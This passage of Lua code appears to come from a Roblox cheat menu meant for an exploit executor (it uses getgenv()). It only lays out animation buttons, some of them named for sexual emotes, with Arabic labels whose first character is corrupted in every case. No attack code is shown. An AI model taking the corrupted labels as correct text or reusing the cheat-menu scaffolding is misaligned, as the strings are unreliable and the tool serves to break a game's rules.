    SneakyAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\133\216\170\216\179\216\170\216\177 "
    SneakyAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    SneakyAnimButton.TextScaled = true
    SneakyAnimButton.TextSize = 14
    SneakyAnimButton.TextWrapped = true
    ToyAnimButton.Name = "ToyAnim_Button"
    ToyAnimButton.Parent = MovingSectionFrame
    ToyAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ToyAnimButton.BackgroundTransparency = 0.5
    ToyAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ToyAnimButton.BorderSizePixel = 0
    ToyAnimButton.Position = UDim2.new(0, 210, 0, 325)
    ToyAnimButton.Size = UDim2.new(0, 150, 0, 30)
    ToyAnimButton.Font = Enum.Font.Oswald
    ToyAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \217\132\216\185\216\168\216\169 "
    ToyAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ToyAnimButton.TextScaled = true
    ToyAnimButton.TextSize = 14
    ToyAnimButton.TextWrapped = true
    KnightAnimButton.Name = "KnightAnim_Button"
    KnightAnimButton.Parent = MovingSectionFrame
    KnightAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    KnightAnimButton.BackgroundTransparency = 0.5
    KnightAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    KnightAnimButton.BorderSizePixel = 0
    KnightAnimButton.Position = UDim2.new(0, 25, 0, 375)
    KnightAnimButton.Size = UDim2.new(0, 150, 0, 30)
    KnightAnimButton.Font = Enum.Font.Oswald
    KnightAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\129\216\167\216\177\216\179 "
    KnightAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    KnightAnimButton.TextScaled = true
    KnightAnimButton.TextSize = 14
    KnightAnimButton.TextWrapped = true
    ConfidentAnimButton.Name = "ConfidentAnim_Button"
    ConfidentAnimButton.Parent = MovingSectionFrame
    ConfidentAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ConfidentAnimButton.BackgroundTransparency = 0.5
    ConfidentAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ConfidentAnimButton.BorderSizePixel = 0
    ConfidentAnimButton.Position = UDim2.new(0, 210, 0, 375)
    ConfidentAnimButton.Size = UDim2.new(0, 150, 0, 30)
    ConfidentAnimButton.Font = Enum.Font.Oswald
    ConfidentAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\136\216\167\216\171\217\130 "
    ConfidentAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ConfidentAnimButton.TextScaled = true
    ConfidentAnimButton.TextSize = 14
    ConfidentAnimButton.TextWrapped = true
    PopstarButton.Name = "PopstarAnim_Button"
    PopstarButton.Parent = MovingSectionFrame
    PopstarButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    PopstarButton.BackgroundTransparency = 0.5
    PopstarButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    PopstarButton.BorderSizePixel = 0
    PopstarButton.Position = UDim2.new(0, 25, 0, 425)
    PopstarButton.Size = UDim2.new(0, 150, 0, 30)
    PopstarButton.Font = Enum.Font.Oswald
    PopstarButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\134\216\172\217\133"
    PopstarButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    PopstarButton.TextScaled = true
    PopstarButton.TextSize = 14
    PopstarButton.TextWrapped = true
    PrincessButton.Name = "PrincessAnim_Button"
    PrincessButton.Parent = MovingSectionFrame
    PrincessButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    PrincessButton.BackgroundTransparency = 0.5
    PrincessButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    PrincessButton.BorderSizePixel = 0
    PrincessButton.Position = UDim2.new(0, 210, 0, 425)
    PrincessButton.Size = UDim2.new(0, 150, 0, 30)
    PrincessButton.Font = Enum.Font.Oswald
    PrincessButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\167\217\133\217\138\216\177"
    PrincessButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    PrincessButton.TextScaled = true
    PrincessButton.TextSize = 14
    PrincessButton.TextWrapped = true
    CowboyAnimButton.Name = "CowboyAnim_Button"
    CowboyAnimButton.Parent = MovingSectionFrame
    CowboyAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    CowboyAnimButton.BackgroundTransparency = 0.5
    CowboyAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    CowboyAnimButton.BorderSizePixel = 0
    CowboyAnimButton.Position = UDim2.new(0, 25, 0, 475)
    CowboyAnimButton.Size = UDim2.new(0, 150, 0, 30)
    CowboyAnimButton.Font = Enum.Font.Oswald
    CowboyAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\177\216\167\216\185\217\138 \216\167\217\132\216\168\217\130\216\177"
    CowboyAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    CowboyAnimButton.TextScaled = true
    CowboyAnimButton.TextSize = 14
    CowboyAnimButton.TextWrapped = true
    PatrolAnimButton.Name = "PatrolAnim_Button"
    PatrolAnimButton.Parent = MovingSectionFrame
    PatrolAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    PatrolAnimButton.BackgroundTransparency = 0.5
    PatrolAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    PatrolAnimButton.BorderSizePixel = 0
    PatrolAnimButton.Position = UDim2.new(0, 210, 0, 475)
    PatrolAnimButton.Size = UDim2.new(0, 150, 0, 30)
    PatrolAnimButton.Font = Enum.Font.Oswald
    PatrolAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\180\216\177\216\183\217\138 "
    PatrolAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    PatrolAnimButton.TextScaled = true
    PatrolAnimButton.TextSize = 14
    PatrolAnimButton.TextWrapped = true
    AnimationButton.Name = "ZombieFEAnim_Button"
    AnimationButton.Parent = MovingSectionFrame
    AnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AnimationButton.BackgroundTransparency = 0.5
    AnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AnimationButton.BorderSizePixel = 0
    AnimationButton.Position = UDim2.new(0, 25, 0, 525)
    AnimationButton.Size = UDim2.new(0, 150, 0, 30)
    AnimationButton.Font = Enum.Font.Oswald
    AnimationButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\178\217\136\217\133\216\168\217\138"
    AnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    AnimationButton.TextScaled = true
    AnimationButton.TextSize = 14
    AnimationButton.TextWrapped = true
    StylishAnimButton.Name = "StylishAnim_Button"
    StylishAnimButton.Parent = MovingSectionFrame
    StylishAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    StylishAnimButton.BackgroundTransparency = 0.5
    StylishAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    StylishAnimButton.BorderSizePixel = 0
    StylishAnimButton.Position = UDim2.new(0, 210, 0, 575)
    StylishAnimButton.Size = UDim2.new(0, 150, 0, 30)
    StylishAnimButton.Font = Enum.Font.Oswald
    StylishAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\133\217\136\216\175\217\132 "
    StylishAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    StylishAnimButton.TextScaled = true
    StylishAnimButton.TextSize = 14
    StylishAnimButton.TextWrapped = true
    RobotAnimButton.Name = "RobotAnim_Button"
    RobotAnimButton.Parent = MovingSectionFrame
    RobotAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    RobotAnimButton.BackgroundTransparency = 0.5
    RobotAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    RobotAnimButton.BorderSizePixel = 0
    RobotAnimButton.Position = UDim2.new(0, 210, 0, 625)
    RobotAnimButton.Size = UDim2.new(0, 150, 0, 30)
    RobotAnimButton.Font = Enum.Font.Oswald
    RobotAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\177\217\136\216\168\217\136\216\170 "
    RobotAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    RobotAnimButton.TextScaled = true
    RobotAnimButton.TextSize = 14
    RobotAnimButton.TextWrapped = true
    BubblyAnimButton.Name = "BubblyAnim_Button"
    BubblyAnimButton.Parent = MovingSectionFrame
    BubblyAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    BubblyAnimButton.BackgroundTransparency = 0.5
    BubblyAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    BubblyAnimButton.BorderSizePixel = 0
    BubblyAnimButton.Position = UDim2.new(0, 25, 0, 625)
    BubblyAnimButton.Size = UDim2.new(0, 150, 0, 30)
    BubblyAnimButton.Font = Enum.Font.Oswald
    BubblyAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\129\216\177\216\173\216\167\217\134 "
    BubblyAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    BubblyAnimButton.TextScaled = true
    BubblyAnimButton.TextSize = 14
    BubblyAnimButton.TextWrapped = true
    StylizedAnimButton.Name = "StylizedAnim_Button"
    StylizedAnimButton.Parent = MovingSectionFrame
    StylizedAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    StylizedAnimButton.BackgroundTransparency = 0.5
    StylizedAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    StylizedAnimButton.BorderSizePixel = 0
    StylizedAnimButton.Position = UDim2.new(0, 210, 0, 525)
    StylizedAnimButton.Size = UDim2.new(0, 150, 0, 30)
    StylizedAnimButton.Font = Enum.Font.Oswald
    StylizedAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\133\217\136\216\182\216\169 "
    StylizedAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    StylizedAnimButton.TextScaled = true
    StylizedAnimButton.TextSize = 14
    StylizedAnimButton.TextWrapped = true
    getgenv().ArmcutAnimationButtonR6.Name = "ArmcutAnimationR6"
    getgenv().ArmcutAnimationButtonR6.Parent = DancingSectionFrame
    getgenv().ArmcutAnimationButtonR6.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().ArmcutAnimationButtonR6.BackgroundTransparency = 0.5
    getgenv().ArmcutAnimationButtonR6.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().ArmcutAnimationButtonR6.BorderSizePixel = 0
    getgenv().ArmcutAnimationButtonR6.Position = UDim2.new(0, 210, 0, 25)
    getgenv().ArmcutAnimationButtonR6.Size = UDim2.new(0, 150, 0, 30)
    getgenv().ArmcutAnimationButtonR6.Font = Enum.Font.Oswald
    getgenv().ArmcutAnimationButtonR6.Text = "\239\191\189\216\183\216\185 \217\138\216\175 (R6)"
    getgenv().ArmcutAnimationButtonR6.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().ArmcutAnimationButtonR6.TextScaled = true
    getgenv().ArmcutAnimationButtonR6.TextSize = 14
    getgenv().ArmcutAnimationButtonR6.TextWrapped = true
    getgenv().BoxesAnimationR6.Name = "BoxesAnimationR6"
    getgenv().BoxesAnimationR6.Parent = DancingSectionFrame
    getgenv().BoxesAnimationR6.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().BoxesAnimationR6.BackgroundTransparency = 0.5
    getgenv().BoxesAnimationR6.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().BoxesAnimationR6.BorderSizePixel = 0
    getgenv().BoxesAnimationR6.Position = UDim2.new(0, 210, 0, 375)
    getgenv().BoxesAnimationR6.Size = UDim2.new(0, 150, 0, 30)
    getgenv().BoxesAnimationR6.Font = Enum.Font.Oswald
    getgenv().BoxesAnimationR6.Text = "\239\191\189\217\136\217\131\216\179\216\167\216\170 (R6)"
    getgenv().BoxesAnimationR6.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().BoxesAnimationR6.TextScaled = true
    getgenv().BoxesAnimationR6.TextSize = 14
    getgenv().BoxesAnimationR6.TextWrapped = true
    getgenv().FaintAnimationButton.Name = "FaintAnimationR6"
    getgenv().FaintAnimationButton.Parent = DancingSectionFrame
    getgenv().FaintAnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().FaintAnimationButton.BackgroundTransparency = 0.5
    getgenv().FaintAnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().FaintAnimationButton.BorderSizePixel = 0
    getgenv().FaintAnimationButton.Position = UDim2.new(0, 210, 0, 75)
    getgenv().FaintAnimationButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().FaintAnimationButton.Font = Enum.Font.Oswald
    getgenv().FaintAnimationButton.Text = "\239\191\189\217\136\217\133 (R6)"
    getgenv().FaintAnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().FaintAnimationButton.TextScaled = true
    getgenv().FaintAnimationButton.TextSize = 14
    getgenv().FaintAnimationButton.TextWrapped = true
    getgenv().HugAnimationR6.Name = "HugAnimationR6"
    getgenv().HugAnimationR6.Parent = DancingSectionFrame
    getgenv().HugAnimationR6.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().HugAnimationR6.BackgroundTransparency = 0.5
    getgenv().HugAnimationR6.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().HugAnimationR6.BorderSizePixel = 0
    getgenv().HugAnimationR6.Position = UDim2.new(0, 210, 0, 125)
    getgenv().HugAnimationR6.Size = UDim2.new(0, 150, 0, 30)
    getgenv().HugAnimationR6.Font = Enum.Font.Oswald
    getgenv().HugAnimationR6.Text = "\239\191\189\216\182\217\134 (R6)"
    getgenv().HugAnimationR6.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().HugAnimationR6.TextScaled = true
    getgenv().HugAnimationR6.TextSize = 14
    getgenv().HugAnimationR6.TextWrapped = true
    getgenv().BangAnimationButton.Name = "BangAnimationR6"
    getgenv().BangAnimationButton.Parent = DancingSectionFrame
    getgenv().BangAnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().BangAnimationButton.BackgroundTransparency = 0.5
    getgenv().BangAnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().BangAnimationButton.BorderSizePixel = 0
    getgenv().BangAnimationButton.Position = UDim2.new(0, 210, 0, 175)
    getgenv().BangAnimationButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().BangAnimationButton.Font = Enum.Font.Oswald
    getgenv().BangAnimationButton.Text = "\239\191\189\216\167\217\134\217\130 (R6)"
    getgenv().BangAnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().BangAnimationButton.TextScaled = true
    getgenv().BangAnimationButton.TextSize = 14
    getgenv().BangAnimationButton.TextWrapped = true
    getgenv().IllusionAnimationR6.Name = "IllusionAnimationR6"
    getgenv().IllusionAnimationR6.Parent = DancingSectionFrame
    getgenv().IllusionAnimationR6.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().IllusionAnimationR6.BackgroundTransparency = 0.5
    getgenv().IllusionAnimationR6.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().IllusionAnimationR6.BorderSizePixel = 0
    getgenv().IllusionAnimationR6.Position = UDim2.new(0, 210, 0, 225)
    getgenv().IllusionAnimationR6.Size = UDim2.new(0, 150, 0, 30)
    getgenv().IllusionAnimationR6.Font = Enum.Font.Oswald
    getgenv().IllusionAnimationR6.Text = "\239\191\189\217\133\217\138\216\182 (R6)"
    getgenv().IllusionAnimationR6.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().IllusionAnimationR6.TextScaled = true
    getgenv().IllusionAnimationR6.TextSize = 14
    getgenv().IllusionAnimationR6.TextWrapped = true
    getgenv().InsaneAnimationButton.Name = "InsaneAnimationR6"
    getgenv().InsaneAnimationButton.Parent = DancingSectionFrame
    getgenv().InsaneAnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().InsaneAnimationButton.BackgroundTransparency = 0.5
    getgenv().InsaneAnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().InsaneAnimationButton.BorderSizePixel = 0
    getgenv().InsaneAnimationButton.Position = UDim2.new(0, 210, 0, 325)
    getgenv().InsaneAnimationButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().InsaneAnimationButton.Font = Enum.Font.Oswald
    getgenv().InsaneAnimationButton.Text = "\239\191\189\216\172\217\134\217\136\217\134 (R6)"
    getgenv().InsaneAnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().InsaneAnimationButton.TextScaled = true
    getgenv().InsaneAnimationButton.TextSize = 14
    getgenv().InsaneAnimationButton.TextWrapped = true
    getgenv().BackpackHeadAnimationR6.Name = "BackpackHeadAnimationR6"
    getgenv().BackpackHeadAnimationR6.Parent = DancingSectionFrame
    getgenv().BackpackHeadAnimationR6.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().BackpackHeadAnimationR6.BackgroundTransparency = 0.5
    getgenv().BackpackHeadAnimationR6.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().BackpackHeadAnimationR6.BorderSizePixel = 0
    getgenv().BackpackHeadAnimationR6.Position = UDim2.new(0, 210, 0, 275)
    getgenv().BackpackHeadAnimationR6.Size = UDim2.new(0, 150, 0, 30)
    getgenv().BackpackHeadAnimationR6.Font = Enum.Font.Oswald
    getgenv().BackpackHeadAnimationR6.Text = "\239\191\189\216\167\216\179 \216\180\217\134\216\183\216\169 (R6)"
    getgenv().BackpackHeadAnimationR6.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().BackpackHeadAnimationR6.TextScaled = true
    getgenv().BackpackHeadAnimationR6.TextSize = 14
    getgenv().BackpackHeadAnimationR6.TextWrapped = true
    getgenv().FloatingHeadAnimationR6.Name = "FloatingHeadAnimationR6"
    getgenv().FloatingHeadAnimationR6.Parent = DancingSectionFrame
    getgenv().FloatingHeadAnimationR6.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().FloatingHeadAnimationR6.BackgroundTransparency = 0.5
    getgenv().FloatingHeadAnimationR6.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().FloatingHeadAnimationR6.BorderSizePixel = 0
    getgenv().FloatingHeadAnimationR6.Position = UDim2.new(0, 210, 0, 425)
    getgenv().FloatingHeadAnimationR6.Size = UDim2.new(0, 150, 0, 30)
    getgenv().FloatingHeadAnimationR6.Font = Enum.Font.Oswald
    getgenv().FloatingHeadAnimationR6.Text = "\239\191\189\216\167\216\179 \216\183\216\167\217\138\216\177 (R6)"
    getgenv().FloatingHeadAnimationR6.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().FloatingHeadAnimationR6.TextScaled = true
    getgenv().FloatingHeadAnimationR6.TextSize = 14
    getgenv().FloatingHeadAnimationR6.TextWrapped = true
    getgenv().JerkingAnimationButton.Name = "JerkingAnimationR6"
    getgenv().JerkingAnimationButton.Parent = DancingSectionFrame
    getgenv().JerkingAnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().JerkingAnimationButton.BackgroundTransparency = 0.5
    getgenv().JerkingAnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().JerkingAnimationButton.BorderSizePixel = 0
    getgenv().JerkingAnimationButton.Position = UDim2.new(0, 210, 0, 475)
    getgenv().JerkingAnimationButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().JerkingAnimationButton.Font = Enum.Font.Oswald
    getgenv().JerkingAnimationButton.Text = "\239\191\189\216\172\217\132\217\138\216\174 (R6)"
    getgenv().JerkingAnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().JerkingAnimationButton.TextScaled = true
    getgenv().JerkingAnimationButton.TextSize = 14
    getgenv().JerkingAnimationButton.TextWrapped = true
    getgenv().SaluteAnimationR15.Name = "SaluteAnimationR15"
    getgenv().SaluteAnimationR15.Parent = DancingSectionFrame
    getgenv().SaluteAnimationR15.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().SaluteAnimationR15.BackgroundTransparency = 0.5
    getgenv().SaluteAnimationR15.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().SaluteAnimationR15.BorderSizePixel = 0
    getgenv().SaluteAnimationR15.Position = UDim2.new(0, 25, 0, 25)
    getgenv().SaluteAnimationR15.Size = UDim2.new(0, 150, 0, 30)
    getgenv().SaluteAnimationR15.Font = Enum.Font.Oswald
    getgenv().SaluteAnimationR15.Text = "\239\191\189\216\173\217\138\216\169 (R15)"
    getgenv().SaluteAnimationR15.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().SaluteAnimationR15.TextScaled = true
    getgenv().SaluteAnimationR15.TextSize = 14
    getgenv().SaluteAnimationR15.TextWrapped = true
    getgenv().DoggyAnimationButton.Name = "DoggyAnimationR15"
    getgenv().DoggyAnimationButton.Parent = DancingSectionFrame
    getgenv().DoggyAnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().DoggyAnimationButton.BackgroundTransparency = 0.5
    getgenv().DoggyAnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().DoggyAnimationButton.BorderSizePixel = 0
    getgenv().DoggyAnimationButton.Position = UDim2.new(0, 25, 0, 75)
    getgenv().DoggyAnimationButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().DoggyAnimationButton.Font = Enum.Font.Oswald
    getgenv().DoggyAnimationButton.Text = "\239\191\189\217\132\216\168 (R15)"
    getgenv().DoggyAnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().DoggyAnimationButton.TextScaled = true
    getgenv().DoggyAnimationButton.TextSize = 14
    getgenv().DoggyAnimationButton.TextWrapped = true
    getgenv().Sb3awyAnimationButton.Name = "Sb3awyAnimationR15"
    getgenv().Sb3awyAnimationButton.Parent = DancingSectionFrame
    getgenv().Sb3awyAnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().Sb3awyAnimationButton.BackgroundTransparency = 0.5
    getgenv().Sb3awyAnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().Sb3awyAnimationButton.BorderSizePixel = 0
    getgenv().Sb3awyAnimationButton.Position = UDim2.new(0, 25, 0, 325)
    getgenv().Sb3awyAnimationButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().Sb3awyAnimationButton.Font = Enum.Font.Oswald
    getgenv().Sb3awyAnimationButton.Text = "\239\191\189\216\168\216\185\216\167\217\136\217\138 (R15)"
    getgenv().Sb3awyAnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().Sb3awyAnimationButton.TextScaled = true
    getgenv().Sb3awyAnimationButton.TextSize = 14
    getgenv().Sb3awyAnimationButton.TextWrapped = true
    getgenv().ZombieWalkAnimationR15.Name = "ZombieWalkAnimationR15"
    getgenv().ZombieWalkAnimationR15.Parent = DancingSectionFrame
    getgenv().ZombieWalkAnimationR15.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().ZombieWalkAnimationR15.BackgroundTransparency = 0.5
    getgenv().ZombieWalkAnimationR15.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().ZombieWalkAnimationR15.BorderSizePixel = 0
    getgenv().ZombieWalkAnimationR15.Position = UDim2.new(0, 25, 0, 425)
    getgenv().ZombieWalkAnimationR15.Size = UDim2.new(0, 150, 0, 30)
    getgenv().ZombieWalkAnimationR15.Font = Enum.Font.Oswald
    getgenv().ZombieWalkAnimationR15.Text = "\239\191\189\217\136\217\133\216\168\217\138 (R15)"
    getgenv().ZombieWalkAnimationR15.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().ZombieWalkAnimationR15.TextScaled = true
    getgenv().ZombieWalkAnimationR15.TextSize = 14
    getgenv().ZombieWalkAnimationR15.TextWrapped = true
    getgenv().FlingArmsButton.Name = "FlingArmsAnimationR15"
    getgenv().FlingArmsButton.Parent = DancingSectionFrame
    getgenv().FlingArmsButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().FlingArmsButton.BackgroundTransparency = 0.5
    getgenv().FlingArmsButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().FlingArmsButton.BorderSizePixel = 0
    getgenv().FlingArmsButton.Position = UDim2.new(0, 25, 0, 475)
    getgenv().FlingArmsButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().FlingArmsButton.Font = Enum.Font.Oswald
    getgenv().FlingArmsButton.Text = "\239\191\189\216\183\217\133 (R15)"
    getgenv().FlingArmsButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().FlingArmsButton.TextScaled = true
    getgenv().FlingArmsButton.TextSize = 14
    getgenv().FlingArmsButton.TextWrapped = true
    getgenv().DolphinAnimationButton.Name = "DolphinAnimationR15"
    getgenv().DolphinAnimationButton.Parent = DancingSectionFrame
    getgenv().DolphinAnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().DolphinAnimationButton.BackgroundTransparency = 0.5
    getgenv().DolphinAnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().DolphinAnimationButton.BorderSizePixel = 0
    getgenv().DolphinAnimationButton.Position = UDim2.new(0, 25, 0, 375)
    getgenv().DolphinAnimationButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().DolphinAnimationButton.Font = Enum.Font.Oswald
    getgenv().DolphinAnimationButton.Text = "\239\191\189\217\136\217\132\217\129\217\138\217\134 (R15)"
    getgenv().DolphinAnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().DolphinAnimationButton.TextScaled = true
    getgenv().DolphinAnimationButton.TextSize = 14
    getgenv().DolphinAnimationButton.TextWrapped = true
    getgenv().SleepyAnimationButton.Name = "SleepyAnimationR15"
    getgenv().SleepyAnimationButton.Parent = DancingSectionFrame
    getgenv().SleepyAnimationButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().SleepyAnimationButton.BackgroundTransparency = 0.5
    getgenv().SleepyAnimationButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().SleepyAnimationButton.BorderSizePixel = 0
    getgenv().SleepyAnimationButton.Position = UDim2.new(0, 25, 0, 125)
    getgenv().SleepyAnimationButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().SleepyAnimationButton.Font = Enum.Font.Oswald
    getgenv().SleepyAnimationButton.Text = "\239\191\189\216\167\216\166\217\133 (R15)"
    getgenv().SleepyAnimationButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().SleepyAnimationButton.TextScaled = true
    getgenv().SleepyAnimationButton.TextSize = 14
    getgenv().SleepyAnimationButton.TextWrapped = true
    getgenv().HugButton.Name = "HugAnimationR15"
    getgenv().HugButton.Parent = DancingSectionFrame
    getgenv().HugButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().HugButton.BackgroundTransparency = 0.5
    getgenv().HugButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().HugButton.BorderSizePixel = 0
    getgenv().HugButton.Position = UDim2.new(0, 25, 0, 175)
    getgenv().HugButton.Size = UDim2.new(0, 150, 0, 30)
    getgenv().HugButton.Font = Enum.Font.Oswald
    getgenv().HugButton.Text = "\239\191\189\216\182\217\134 (R15)"
    getgenv().HugButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().HugButton.TextScaled = true
    getgenv().HugButton.TextSize = 14
    getgenv().HugButton.TextWrapped = true
    getgenv().CrazyAnimationR15.Name = "CrazyAnimationR15"
    getgenv().CrazyAnimationR15.Parent = DancingSectionFrame
    getgenv().CrazyAnimationR15.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().CrazyAnimationR15.BackgroundTransparency = 0.5
    getgenv().CrazyAnimationR15.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().CrazyAnimationR15.BorderSizePixel = 0
    getgenv().CrazyAnimationR15.Position = UDim2.new(0, 25, 0, 225)
    getgenv().CrazyAnimationR15.Size = UDim2.new(0, 150, 0, 30)
    getgenv().CrazyAnimationR15.Font = Enum.Font.Oswald
    getgenv().CrazyAnimationR15.Text = "\239\191\189\216\174\216\168\217\132 (R15)"
    getgenv().CrazyAnimationR15.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().CrazyAnimationR15.TextScaled = true
    getgenv().CrazyAnimationR15.TextSize = 14
    getgenv().CrazyAnimationR15.TextWrapped = true
